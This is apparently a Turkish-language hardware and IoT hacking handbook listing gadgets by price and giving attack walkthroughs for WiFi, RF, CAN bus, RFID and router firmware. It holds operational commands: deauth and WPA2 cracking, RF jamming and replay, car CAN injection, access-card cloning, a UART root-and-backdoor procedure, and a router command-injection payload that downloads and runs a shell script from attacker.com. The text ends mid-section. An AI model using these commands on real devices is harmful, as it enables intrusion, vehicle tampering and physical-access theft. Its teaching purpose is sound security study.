# Hacking_Gadgets



# 🔧 Hardware Hacking & IoT Security El Kitabı

## 📡 İÇİNDEKİLER
1. [Hardware Hacking Araçları](#hardware-hacking-araçları)
2. [IoT Hacking Gadgets](#iot-hacking-gadgets)
3. [Firmware Analiz Araçları](#firmware-analiz-araçları)
4. [Radio Frequency (RF) Hacking](#radio-frequency-rf-hacking)
5. [Pratik Uygulama Senaryoları](#pratik-uygulama-senaryoları)
6. [Öğrenme Yol Haritası](#öğrenme-yol-haritası)

---

# BÖLÜM 1: HARDWARE HACKING ARAÇLARI

## 1.1 Etki Gücüne Göre Sınıflandırma

### 🔴 SEVİYE 1: BAŞLANGIÇ (0-500₺)
**Temel elektronik ve hacking öğrenimi için**

#### Arduino Uno/Nano
- **Fiyat:** ~100-200₺
- **Kullanım:** IoT cihaz prototipleme, basit saldırılar
- **Etki Gücü:** ⭐⭐☆☆☆
- **Öğrenme Eğrisi:** Kolay
```cpp
// Örnek: Bad USB (Klavye emülasyonu)
#include <Keyboard.h>

void setup() {
  Keyboard.begin();
  delay(2000);
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  delay(100);
  Keyboard.releaseAll();
  delay(200);
  Keyboard.print("cmd");
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
}
```

#### ESP8266/ESP32
- **Fiyat:** ~50-150₺
- **Kullanım:** WiFi hacking, deauth attacks, evil twin
- **Etki Gücü:** ⭐⭐⭐☆☆
- **Özellikler:**
  - Built-in WiFi
  - Düşük güç tüketimi
  - MicroPython desteği
```python
# Deauth attack example (ESP8266)
from wifi_deauth import deauth_attack
deauth_attack(target_mac="AA:BB:CC:DD:EE:FF", count=100)
```

#### USB Rubber Ducky Clone (Digispark)
- **Fiyat:** ~30-50₺
- **Kullanım:** Keyboard injection attacks
- **Etki Gücü:** ⭐⭐⭐☆☆
```
REM Opens calculator on Windows
DELAY 1000
GUI r
DELAY 500
STRING calc
ENTER
```

#### Logic Analyzer (8 Channel)
- **Fiyat:** ~100-200₺
- **Kullanım:** SPI, I2C, UART protokol analizi
- **Etki Gücü:** ⭐⭐⭐⭐☆
- **Yazılım:** Pulseview, Sigrok

---

### 🟠 SEVİYE 2: ORTA (500-2000₺)
**Ciddi hardware hacking için**

#### Raspberry Pi 4
- **Fiyat:** ~1000-1500₺
- **Kullanım:** Portable hacking station, MitM attacks
- **Etki Gücü:** ⭐⭐⭐⭐☆
- **Projeler:**
  - PwnPi (portable pentest station)
  - PiHole (network-wide ad blocking)
  - WiFi Pineapple alternative

#### Bus Pirate v3.6
- **Fiyat:** ~500-800₺
- **Kullanım:** SPI, I2C, UART, 1-Wire iletişimi
- **Etki Gücü:** ⭐⭐⭐⭐☆
```
# UART sniffing example
HiZ> m    # mode
3         # UART
9600      # baud rate
(1)       # macro to sniff
```

#### FTDI FT232H Breakout
- **Fiyat:** ~300-500₺
- **Kullanım:** SPI Flash okuma/yazma, JTAG
- **Etki Gücü:** ⭐⭐⭐⭐☆

#### HackRF One
- **Fiyat:** ~3000-5000₺ (Seviye 3'e de girer)
- **Kullanım:** 1 MHz - 6 GHz SDR (Software Defined Radio)
- **Etki Gücü:** ⭐⭐⭐⭐⭐
- **Saldırı Türleri:**
  - RF replay attacks
  - Signal jamming
  - GPS spoofing
  - 433/315MHz device hacking

#### JTAGulator
- **Fiyat:** ~1500-2000₺
- **Kullanım:** JTAG/UART pinlerini otomatik bulma
- **Etki Gücü:** ⭐⭐⭐⭐☆

---

### 🔴 SEVİYE 3: İLERİ (2000-10000₺)
**Profesyonel hardware hacking**

#### ChipWhisperer
- **Fiyat:** ~2000-5000₺
- **Kullanım:** Side-channel attacks, power analysis
- **Etki Gücü:** ⭐⭐⭐⭐⭐
- **Saldırı Türleri:**
  - Differential Power Analysis (DPA)
  - Correlation Power Analysis (CPA)
  - Glitch attacks

#### Proxmark3 RDV4
- **Fiyat:** ~2500-3500₺
- **Kullanım:** RFID/NFC cloning, sniffing
- **Etki Gücü:** ⭐⭐⭐⭐⭐
```bash
# Mifare Classic okuma
pm3 --> hf mf autopwn

# UID clone
pm3 --> hf mf csetuid 12345678
```
- **Desteklenen Protokoller:**
  - Mifare Classic/Ultralight
  - iClass
  - HID Prox
  - EM410x
  - ISO14443A/B

#### Flipper Zero
- **Fiyat:** ~3000-4000₺
- **Kullanım:** Multi-tool (RFID, NFC, IR, Sub-GHz)
- **Etki Gücü:** ⭐⭐⭐⭐☆
- **Özellikler:**
  - Sub-1GHz transceiver (433/868/915 MHz)
  - 125kHz RFID reader
  - 13.56MHz NFC
  - IR transceiver
  - BadUSB
  - GPIO pins

#### USBNinja
- **Fiyat:** ~1500-2000₺
- **Kullanım:** Advanced BadUSB, remote control
- **Etki Gücü:** ⭐⭐⭐⭐☆
- **Özellikler:**
  - WiFi controlled
  - Looks like normal cable
  - Keystroke injection

---

### ⚫ SEVİYE 4: PROFESYONEL (10000₺+)
**Endüstriyel ve ileri seviye**

#### Riscure Inspector
- **Fiyat:** ~50,000$+
- **Kullanım:** Professional side-channel analysis
- **Etki Gücü:** ⭐⭐⭐⭐⭐
- **Kullanım Alanı:** Bankacılık, askeri

#### Oscilloscope (High-end)
- **Fiyat:** ~10,000₺+
- **Örnek:** Rigol DS1054Z (entry), Keysight DSOX4024A (pro)
- **Kullanım:** Side-channel attacks, signal analysis
- **Etki Gücü:** ⭐⭐⭐⭐⭐

#### Hot Air Rework Station
- **Fiyat:** ~3000-10000₺
- **Kullanım:** Chip removal, reflow
- **Etki Gücü:** ⭐⭐⭐⭐☆

---

# BÖLÜM 2: IoT HACKING GADGETS

## 2.1 WiFi Hacking

### WiFi Pineapple Mark VII
- **Fiyat:** ~4000-5000₺
- **Kullanım:** Evil Twin, MitM, Credential harvesting
- **Etki Gücü:** ⭐⭐⭐⭐⭐
```bash
# Modules
- Evil Portal: Fake captive portal
- Recon: Probing clients
- Deauth: Disconnect clients
- PineAP: SSID spoofing
```

### Alfa AWUS036ACH
- **Fiyat:** ~500-800₺
- **Kullanım:** Monitor mode, packet injection
- **Etki Gücü:** ⭐⭐⭐⭐☆
- **Chipset:** Realtek RTL8812AU
- **Features:** Dual-band (2.4/5GHz), High power

```bash
# Kali Linux ile kullanım
airmon-ng start wlan0
airodump-ng wlan0mon
aireplay-ng --deauth 10 -a [AP_MAC] wlan0mon
```

---

## 2.2 Bluetooth Hacking

### Ubertooth One
- **Fiyat:** ~1500-2500₺
- **Kullanım:** Bluetooth LE sniffing
- **Etki Gücü:** ⭐⭐⭐⭐☆
```bash
# BLE sniffing
ubertooth-btle -f -c capture.pcap

# Analysis with Wireshark
wireshark capture.pcap
```

### nRF52840 Dongle
- **Fiyat:** ~200-300₺
- **Kullanım:** BLE development, sniffing
- **Etki Gücü:** ⭐⭐⭐☆☆

---

## 2.3 Zigbee/Z-Wave

### Atmel RZRaven
- **Fiyat:** ~500-1000₺ (discontinued, alternatifler var)
- **Kullanım:** Zigbee sniffing
- **Etki Gücü:** ⭐⭐⭐⭐☆

### Z-Wave.Me Z-Stick
- **Fiyat:** ~1000-1500₺
- **Kullanım:** Z-Wave network access
- **Etki Gücü:** ⭐⭐⭐☆☆

---

## 2.4 CAN Bus (Automotive)

### CANtact
- **Fiyat:** ~1000-1500₺
- **Kullanım:** CAN bus sniffing, injection
- **Etki Gücü:** ⭐⭐⭐⭐⭐
```python
import can

bus = can.interface.Bus(bustype='socketcan', channel='can0')
msg = can.Message(arbitration_id=0x123, data=[0, 1, 2, 3, 4, 5, 6, 7])
bus.send(msg)
```

### OBD-II to USB Adapter
- **Fiyat:** ~200-500₺
- **Kullanım:** Car diagnostics, CAN sniffing
- **Etki Gücü:** ⭐⭐⭐☆☆

---

# BÖLÜM 3: FIRMWARE ANALIZ ARAÇLARI

## 3.1 Firmware Extraction

### SPI Flash Programmer
#### CH341A Programmer
- **Fiyat:** ~50-100₺
- **Kullanım:** SPI Flash okuma/yazma
- **Etki Gücü:** ⭐⭐⭐⭐☆
```bash
# Read firmware
flashrom -p ch341a_spi -r firmware.bin

# Write firmware
flashrom -p ch341a_spi -w modified_firmware.bin
```

#### Chip Clamp (SOIC8/SOIC16)
- **Fiyat:** ~100-200₺
- **Kullanım:** In-circuit programming
- **Etki Gücü:** ⭐⭐⭐⭐☆

---

## 3.2 Firmware Analysis Software

### Binwalk
```bash
# Extract firmware
binwalk -e firmware.bin

# Entropy analysis (detect encryption)
binwalk -E firmware.bin

# Find file signatures
binwalk --signature firmware.bin
```

### Firmware Analysis Toolkit (FAT)
```bash
git clone https://github.com/attify/firmware-analysis-toolkit
./fat.py firmware.bin

# Features:
- Automatic extraction
- Filesystem emulation
- Network service discovery
```

### Ghidra
- **Fiyat:** FREE (NSA tarafından açık kaynak yapıldı)
- **Kullanım:** Reverse engineering, disassembly
- **Etki Gücü:** ⭐⭐⭐⭐⭐
```
Features:
- Multi-platform (ARM, MIPS, x86, etc.)
- Decompiler
- Scripting (Python, Java)
- Collaborative RE
```

### IDA Pro
- **Fiyat:** Free version / Pro ~5000$
- **Kullanım:** Advanced disassembly
- **Etki Gücü:** ⭐⭐⭐⭐⭐

### Radare2
- **Fiyat:** FREE
- **Kullanım:** Command-line RE framework
```bash
# Basic analysis
r2 firmware.bin
aaa              # Analyze all
pdf @ main       # Disassemble main function
VV               # Visual mode (graph)
```

---

## 3.3 Dynamic Analysis

### QEMU
```bash
# ARM firmware emulation
qemu-system-arm -M versatilepb -kernel firmware.bin -nographic

# MIPS router firmware
qemu-system-mips -M malta -kernel vmlinux -hda rootfs.ext2 -append "root=/dev/hda"
```

### Firmadyne
```bash
# Automated firmware emulation
git clone --recursive https://github.com/firmadyne/firmadyne
./download.sh
./makeImage.sh firmware.bin
./run.sh 1
```

---

# BÖLÜM 4: RADIO FREQUENCY (RF) HACKING

## 4.1 Sub-GHz Devices

### RTL-SDR
- **Fiyat:** ~300-600₺
- **Kullanım:** Passive listening (24MHz - 1.7GHz)
- **Etki Gücü:** ⭐⭐⭐☆☆
```bash
# Scan frequencies
rtl_power -f 433M:434M:100k -i 10 scan.csv

# Listen to FM radio
rtl_fm -M wbfm -f 98.5M | play -r 32k -t raw -e s -b 16 -c 1 -V1 -
```

### HackRF One (tekrar)
**Rolling Code Attacks:**
```bash
# Record signal
hackrf_transfer -r signal.raw -f 433920000 -s 2000000

# Replay attack
hackrf_transfer -t signal.raw -f 433920000 -s 2000000 -x 20

# Jam frequency
hackrf_transfer -t /dev/zero -f 433920000 -s 2000000
```

### YardStick One
- **Fiyat:** ~1500-2000₺
- **Kullanım:** Sub-1GHz transceiver
- **Etki Gücü:** ⭐⭐⭐⭐☆
```python
from rflib import *

d = RfCat()
d.setFreq(433920000)
d.setMdmModulation(MOD_ASK_OOK)
d.setMdmDRate(4800)
d.RFxmit("payload_here")
```

---

## 4.2 Signal Analysis

### Universal Radio Hacker (URH)
```bash
# Features:
- Demodulation
- Protocol analysis
- Signal generation
- Fuzzing

# Example workflow:
1. Capture with RTL-SDR/HackRF
2. Import to URH
3. Analyze protocol
4. Generate custom packets
```

### GNU Radio
```python
# Create flowgraph
- Source: RTL-SDR
- Filters: Low Pass
- Demodulator: FM/AM/ASK
- Sink: Audio/File
```

---

## 4.3 Common IoT Frequencies

```
315 MHz  → US garage doors, car keys
433 MHz  → EU devices, weather stations, IoT sensors
868 MHz  → EU Z-Wave, LoRa
915 MHz  → US ISM band, LoRa
2.4 GHz  → WiFi, Bluetooth, Zigbee
5 GHz    → WiFi (newer)
```

---

# BÖLÜM 5: PRATIK UYGULAMA SENARYOLARI

## 5.1 Smart Home Hacking

### Scenario 1: Smart Light Bulb (Zigbee)

**Hedef:** Philips Hue kontrolü

**Araçlar:**
- Atmel RZRaven / CC2531 USB stick
- Wireshark + Zigbee dissector
- Killerbee framework

**Adımlar:**
```bash
# 1. Scan Zigbee networks
zbstumbler -c 11

# 2. Capture traffic
zbdump -c 11 -w capture.pcap

# 3. Analyze in Wireshark
wireshark capture.pcap

# 4. Replay/Modify commands
zbreplay -c 11 -f command.pcap
```

**Savunma:**
- Firmware güncellemeleri
- Network segmentation
- Strong encryption keys

---

### Scenario 2: Smart Lock (Bluetooth LE)

**Hedef:** August Smart Lock

**Araçlar:**
- Ubertooth One
- Bluetooth protocol analyzer

**Adımlar:**
```bash
# 1. Discover BLE devices
sudo hcitool lescan

# 2. Connect and enumerate
gatttool -b AA:BB:CC:DD:EE:FF --interactive
connect
characteristics

# 3. Sniff pairing process
ubertooth-btle -f -c pairing.pcap

# 4. Crack PIN (if weak)
crackle -i pairing.pcap -o decrypted.pcap
```

**Zafiyetler:**
- Weak pairing (Just Works)
- Insufficient authentication
- Replay attacks

---

## 5.2 Router Firmware Hacking

### Scenario: TP-Link Router Backdoor

**Adımlar:**

**1. Firmware İndirme:**
```bash
wget https://static.tp-link.com/firmware.bin
```

**2. Extraction:**
```bash
binwalk -e firmware.bin
cd _firmware.bin.extracted
ls -la
# Genellikle squashfs-root/ bulunur
```

**3. Filesystem Analizi:**
```bash
cd squashfs-root/
find . -name "*.conf" | xargs grep -i "password"
find . -name "*.sh" | xargs grep -i "telnet\|backdoor"
```

**4. Web Interface Analizi:**
```bash
cd www/
grep -r "eval\|exec\|system" *.php
# Command injection araştırması
```

**5. Binary Analizi (httpd):**
```bash
file bin/httpd
# ELF 32-bit LSB executable, MIPS

strings bin/httpd | grep -i "admin\|root\|password"

# Ghidra ile detaylı analiz
ghidra &
# Import bin/httpd
```

**6. Emulation:**
```bash
# QEMU ile çalıştırma
sudo chroot . ./bin/httpd
# veya
firmadyne ile otomatik
```

**7. Exploit Geliştirme:**
```python
import requests

# Command injection
payload = "; wget http://attacker.com/shell.sh; sh shell.sh #"
response = requests.post(
    "http://192.168.1.1/cgi-bin/admin",
    data={"command": payload},
    auth=("admin", "admin")
)
```

**Gerçek Zafiyet Örnekleri:**
- CVE-2020-10882: TP-Link command injection
- CVE-2021-20090: Multiple routers RCE
- CVE-2022-26258: D-Link backdoor account

---

## 5.3 Car Hacking

### Scenario: CAN Bus Message Injection

**Araçlar:**
- CANtact / OBD-II adapter
- SocketCAN (Linux)
- ICSim (practice tool)

**Setup:**
```bash
# 1. Install can-utils
sudo apt install can-utils

# 2. Bring up CAN interface
sudo ip link set can0 type can bitrate 500000
sudo ip link set up can0

# 3. Monitor CAN traffic
candump can0

# 4. Practice with ICSim
git clone https://github.com/zombieCraig/ICSim
cd ICSim
make
./icsim vcan0 &
./controls vcan0
```

**Real Attack:**
```bash
# Unlock doors (hypothetical)
cansend can0 123#FF00000000000000

# Speedometer manipulation
while true; do
  cansend can0 456#00$SPEED0000000000
  sleep 0.1
done
```

**Savunma:**
- CAN message authentication (CMAC)
- Network segmentation
- Anomaly detection

---

## 5.4 RFID Cloning

### Scenario: Office Access Card

**Araçlar:**
- Proxmark3 RDV4

**Low Frequency (125kHz):**
```bash
# Read EM410x card
proxmark3> lf search
# EM410x Tag ID: 1234567890

# Clone to T5577
proxmark3> lf em 410x clone 1234567890
```

**High Frequency (13.56MHz Mifare):**
```bash
# Check card type
proxmark3> hf search
# Mifare Classic 1K

# Autopwn (automated attack)
proxmark3> hf mf autopwn

# Manual key attack
proxmark3> hf mf chk *1 ? t
# Keys found: FFFFFFFFFFFF, A0A1A2A3A4A5

# Dump data
proxmark3> hf mf dump

# Clone to magic card
proxmark3> hf mf cload dump.eml
```

---

# BÖLÜM 6: ÖĞRENME YOL HARİTASI

## 6.1 Temel Bilgiler (0-3 Ay)

### Elektronik Temelleri
```
✓ Ohm Kanunu (V = I × R)
✓ Temel bileşenler:
  - Resistor (Direnç)
  - Capacitor (Kondansatör)
  - Transistor
  - LED, Diode
✓ Multimetre kullanımı
✓ Breadboard prototyping
```

**Projeler:**
1. LED yakma (Arduino)
2. Button input okuma
3. Sensör okuma (DHT11 sıcaklık)

### Communication Protocols
```
✓ UART (Serial)
  - TX, RX pinleri
  - Baud rate
  - Start/stop bits

✓ SPI (Serial Peripheral Interface)
  - MOSI, MISO, SCK, CS
  - Full-duplex
  - Fast

✓ I2C (Inter-Integrated Circuit)
  - SDA, SCL
  - Multi-master
  - Address-based
```

**Pratik:**
```python
# Arduino: UART ile veri gönderme
Serial.begin(9600);
Serial.println("Hello from UART!");

# I2C Scanner
Wire.begin();
Wire.beginTransmission(address);
if (Wire.endTransmission() == 0) {
  Serial.print("Found device at 0x");
  Serial.println(address, HEX);
}
```

---

## 6.2 IoT Güvenlik (3-6 Ay)

### WiFi Security
```
WEP  → ❌ BROKEN (2001)
WPA  → ❌ DEPRECATED (2003)
WPA2 → ⚠️  OK (KRACK attack 2017)
WPA3 → ✅ RECOMMENDED (2018)
```

**Saldırılar:**
```bash
# 1. WPA2 Handshake capture
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon

# 2. Deauth to force reconnect
aireplay-ng --deauth 10 -a AA:BB:CC:DD:EE:FF wlan0mon

# 3. Crack with wordlist
aircrack-ng -w rockyou.txt capture-01.cap

# 4. Or Hashcat (GPU accelerated)
hashcat -m 22000 capture.hc22000 rockyou.txt
```

**Savunma:**
- WPA3 kullanımı
- Güçlü passphrase (20+ karakter)
- MAC filtering (zayıf ama ekstra katman)
- SSID hiding (zayıf ama ekstra katman)

### BLE Security
```
Pairing Methods:
1. Just Works        → ❌ No security
2. Passkey Entry     → ⚠️  OK (6-digit PIN)
3. Numeric Comparison→ ✅ Better
4. Out of Band (NFC) → ✅ Best
```

**Common Vulnerabilities:**
- Unencrypted characteristics
- Hardcoded PINs
- No authentication

---

## 6.3 Hardware Hacking (6-12 Ay)

### UART Exploitation

**Pin Identification:**
```
VCC  → ~3.3V or 5V (always on)
GND  → 0V
TX   → Idle high (~3.3V), fluctuates when transmitting
RX   → Idle high, receives data
```

**Tools:**
- Multimeter (voltage check)
- Logic analyzer (signal identification)
- USB-to-UART adapter (FT232, CP2102)

**Exploitation:**
```bash
# 1. Find baud rate
baudrate.py -p /dev/ttyUSB0
# Common: 9600, 38400, 57600, 115200

# 2. Connect with screen
screen /dev/ttyUSB0 115200

# 3. Interrupt boot process (press key during boot)
# You might get bootloader shell (U-Boot)

# 4. Modify boot parameters
setenv bootargs "root=/dev/mtdblock2 init=/bin/sh"
boot

# Now you have root shell!
```

**Real Example: Router UART Root:**
```
1. Open router case
2. Identify 4-pin header
3. Connect GND, TX, RX (NOT VCC usually)
4. Power on router
5. Press Enter during boot
6. Modify bootargs to /bin/sh
7. Mount filesystem read-write
8. Change root password
9. Enable telnet/SSH
10. Persistent backdoor
```

---

### JTAG Debugging

**Pin Identification:**
```
TDI  → Test Data In
TDO  → Test Data Out
TCK  → Test Clock
TMS  → Test Mode Select
TRST → Test Reset (optional)
```

**Tools:**
- JTAGulator (automatic detection)
- OpenOCD (debugging software)
- Bus Pirate (cheap alternative)

**Process:**
```bash
# 1. Automatic JTAG detection
jtagulator
> i  # idcode scan
> Enter voltage (3.3)
# Pins found!

# 2. OpenOCD connection
openocd -f interface/jlink.cfg -f target/stm32f1x.cfg

# 3. Telnet to OpenOCD
telnet localhost 4444

# 4. Dump flash
> flash read_bank 0 firmware.bin

# 5. Modify firmware
# ... edit firmware.bin ...

# 6. Write back
> flash write_bank 0 firmware_mod.bin 0
```

---

### Side-Channel Attacks

**Power Analysis:**
```python
# ChipWhisperer example
import chipwhisperer as cw

scope = cw.scope()
target = cw.target(scope)

# Capture power traces during AES encryption
traces = []
for key_guess in range(256):
    scope.arm()
    target.simpleserial_write('p', plaintext)
    scope.capture()
    trace = scope.get_last_trace()
    traces.append(trace)

# Perform CPA attack
results = cw.analyzer.cpa(traces, plaintexts)
recovered_key = results.find_key()
```

**Glitch Attacks:**
```
1. Identify critical instruction (e.g., password check)
2. Monitor power consumption
3. Inject voltage glitch at precise moment
4. Skip security check
```

---

## 6.4 Firmware Reverse Engineering (12-18 Ay)

### Architecture Basics

**ARM Assembly:**
```assembly
; Function prologue
push {r4, lr}      ; Save registers
sub sp, sp, #16    ; Allocate stack space

; Function body
mov r0, #42        ; Return value = 42

; Function epilogue
add sp, sp, #16    ; Deallocate stack
pop {r4, pc}       ; Restore and return
```

**MIPS Assembly:**
```assembly
addiu $sp, $sp, -8   ; Allocate stack
sw $ra, 4($sp)       ; Save return address

li $v0, 42           ; Return value = 42

lw $ra, 4($sp)       ; Restore return address
addiu $sp, $sp, 8    ; Deallocate stack
jr $ra               ; Return
```

### Vulnerability Discovery

**Buffer Overflow:**
```c
// Vulnerable code
void vulnerable_function(char *input) {
    char buffer[64];
    strcpy(buffer, input);  // No bounds checking!
}

// Exploit
payload = "A" * 64 + struct.pack("<I", 0x41424344)  # Overwrite return address
```

**Format String:**
```c
// Vulnerable
printf(user_input);  // ❌

// Safe
printf("%s", user_input);  // ✅

// Exploit
%x %x %x %x         # Leak stack
%n                  # Write to memory
```

**Command Injection:**
```c
